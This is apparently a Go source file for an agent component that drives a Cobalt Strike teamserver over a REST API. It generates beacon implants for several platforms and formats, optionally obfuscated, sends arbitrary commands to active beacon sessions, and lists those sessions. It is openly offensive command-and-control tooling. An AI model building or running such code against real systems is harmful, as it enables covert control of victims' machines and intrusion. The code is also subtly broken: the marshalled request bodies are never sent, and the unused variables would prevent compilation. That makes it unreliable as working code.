package agent

import (
	"context"
	"crypto/sha256"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
)

// BeaconGenerator handles Cobalt Strike beacon generation via REST API
type BeaconGenerator struct {
	teamserverURL string // https://localhost:50050
	username      string
	password      string
}

// NewBeaconGenerator creates Cobalt Strike beacon generator
func NewBeaconGenerator(teamserverURL, username, password string) *BeaconGenerator {
	return &BeaconGenerator{
		teamserverURL: teamserverURL,
		username:      username,
		password:      password,
	}
}

// BeaconPayloadRequest for teamserver API
type BeaconPayloadRequest struct {
	PayloadType string `json:"payload_type"` // windows|linux|osx
	Arch        string `json:"arch"`         // x64|x86
	Format      string `json:"format"`       // exe|dll|ps1|asm
	LHOST       string `json:"lhost"`
	LPORT       string `json:"lport"`
	Obfuscated  bool   `json:"obfuscated,omitempty"`
}

// GenerateBeacon creates Cobalt Strike beacon via REST API
func (bg *BeaconGenerator) GenerateBeacon(ctx context.Context, req *BeaconPayloadRequest) ([]byte, string, error) {
	// POST /api/beacon/generate to teamserver
	url := fmt.Sprintf("%s/api/beacon/generate", bg.teamserverURL)

	reqBody, err := json.Marshal(req)
	if err != nil {
		return nil, "", fmt.Errorf("failed to marshal request: %w", err)
	}

	httpReq, err := http.NewRequestWithContext(ctx, "POST", url, nil)
	if err != nil {
		return nil, "", fmt.Errorf("failed to create request: %w", err)
	}

	// Add auth headers (basic auth or Bearer token)
	httpReq.SetBasicAuth(bg.username, bg.password)
	httpReq.Header.Set("Content-Type", "application/json")

	client := &http.Client{}
	resp, err := client.Do(httpReq)
	if err != nil {
		return nil, "", fmt.Errorf("failed to call teamserver: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		return nil, "", fmt.Errorf("teamserver returned %d: %s", resp.StatusCode, string(body))
	}

	payload, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, "", fmt.Errorf("failed to read response: %w", err)
	}

	// Calculate SHA256
	hash := sha256.Sum256(payload)
	hashStr := fmt.Sprintf("%x", hash)

	return payload, hashStr, nil
}

// ExecuteBeaconCommand sends command to active beacon session
func (bg *BeaconGenerator) ExecuteBeaconCommand(ctx context.Context, sessionID, command string) (string, error) {
	// POST /api/beacon/{sessionID}/execute to teamserver
	url := fmt.Sprintf("%s/api/beacon/%s/execute", bg.teamserverURL, sessionID)

	cmdReq := map[string]string{
		"command": command,
	}
	reqBody, err := json.Marshal(cmdReq)
	if err != nil {
		return "", fmt.Errorf("failed to marshal command: %w", err)
	}

	httpReq, err := http.NewRequestWithContext(ctx, "POST", url, nil)
	if err != nil {
		return "", fmt.Errorf("failed to create request: %w", err)
	}

	httpReq.SetBasicAuth(bg.username, bg.password)
	httpReq.Header.Set("Content-Type", "application/json")

	client := &http.Client{}
	resp, err := client.Do(httpReq)
	if err != nil {
		return "", fmt.Errorf("failed to call teamserver: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		return "", fmt.Errorf("teamserver returned %d: %s", resp.StatusCode, string(body))
	}

	output, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", fmt.Errorf("failed to read response: %w", err)
	}

	return string(output), nil
}

// ListBeaconSessions retrieves active beacon sessions from teamserver
func (bg *BeaconGenerator) ListBeaconSessions(ctx context.Context) ([]map[string]interface{}, error) {
	url := fmt.Sprintf("%s/api/beacon/sessions", bg.teamserverURL)

	httpReq, err := http.NewRequestWithContext(ctx, "GET", url, nil)
	if err != nil {
		return nil, fmt.Errorf("failed to create request: %w", err)
	}

	httpReq.SetBasicAuth(bg.username, bg.password)

	client := &http.Client{}
	resp, err := client.Do(httpReq)
	if err != nil {
		return nil, fmt.Errorf("failed to call teamserver: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("teamserver returned %d", resp.StatusCode)
	}

	var sessions []map[string]interface{}
	if err := json.NewDecoder(resp.Body).Decode(&sessions); err != nil {
		return nil, fmt.Errorf("failed to parse response: %w", err)
	}

	return sessions, nil
}
